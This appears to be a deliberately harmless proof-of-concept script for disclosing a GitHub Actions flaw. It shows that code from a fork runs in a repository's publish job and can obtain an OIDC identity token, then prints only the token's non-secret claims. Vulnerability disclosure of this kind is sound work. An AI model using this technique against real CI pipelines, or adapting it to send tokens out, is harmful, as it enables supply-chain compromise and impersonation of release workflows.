// Harmless proof. Requests an OIDC token for a dummy audience and prints only
// its non-secret claims. The token itself is never printed or sent anywhere.
console.log('PROOF 1: code from the fork runs in the publish job of', process.env.GITHUB_REPOSITORY);
const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const key = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
if (!url || !key) {
  console.log('PROOF 2: no OIDC access');
  process.exit(0);
}
const res = await fetch(url + '&audience=release-lab-demo', { headers: { Authorization: 'Bearer ' + key } });
const { value } = await res.json();
const c = JSON.parse(Buffer.from(value.split('.')[1], 'base64url'));
console.log('PROOF 2: OIDC identity issued to the fork code:');
for (const k of ['repository', 'workflow_ref', 'ref', 'event_name']) console.log('  ', k, '=', c[k]);
